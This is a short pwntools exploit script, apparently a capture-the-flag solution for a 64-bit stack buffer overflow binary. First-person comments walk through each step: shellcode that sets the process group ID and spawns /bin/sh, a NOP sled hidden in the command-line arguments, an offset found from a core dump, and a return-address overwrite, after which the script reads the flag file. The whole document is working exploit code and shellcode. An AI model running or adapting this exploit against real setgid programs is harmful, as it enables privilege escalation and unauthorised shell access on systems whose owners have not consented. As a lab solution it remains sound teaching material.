from pwn import *
import os, re

DEBUG = False
elf = ELF('./stack-ovfl-no-envp-64')
context.arch = 'amd64'

# I defined the 64-bit shellcode using the syscall interface to get the EGID,
#   set the process privileges with setregid, and finally execute

shellcode = asm('''
    .att_syntax
    .att_mnemonic
    
    push $108
    pop %rax
    syscall

    mov %rax, %rdi
    mov %rax, %rsi
    push $114
    pop %rax
    syscall

    xor %rdx, %rdx
    push %rdx
    movabs $0x68732f6e69622f2f, %rbx
    push %rbx
    
    mov %rsp, %rdi
    xor %rsi, %rsi
    push $59
    pop %rax
    syscall
''')

# Since the program wipes the environment variables, I placed the shellcode
#   into the command-line arguments (argv). I added a 2000-byte
#   NOP sled to ensure the CPU has a safe place to land.

arg_payload = b'\x90' * 2000 + shellcode

# I ran the program with my shellcode in the arguments and used a 64-bit
#   cyclic pattern (n=8) to trigger a crash and generate a core dump.

io = elf.process(argv=[elf.path, arg_payload], env={}, setuid=False)
io.sendline(cyclic(1000, n=8))
io.wait()
core = io.corefile

# I used the core file to find the address of my NOP sled on the stack
#   and calculated the exact offset to the return address using the
#   fault address. Then I removed the core file.

buffer_address = core.stack.find(b'\x90' * 1000)
fault_address = core.fault_addr
offset = cyclic_find(fault_address, n=8)
os.unlink(core.path)

if DEBUG:
    context.log_level = 'DEBUG'
    context.terminal = ['tmux', 'splitw', '-h']
    io = gdb.debug([elf.path, arg_payload], env={})
else:
    io = elf.process(argv=[elf.path, arg_payload], env={})

# I built the final payload by padding with 'A's up to the discovered offset
#   and appending the 64-bit address of the shellcode in the arguments
#   using p64(). This redirects the program to my NOP sled.

payload = b'A' * offset
payload += p64(buffer_address)
io.sendlineafter(b'name: \n', payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
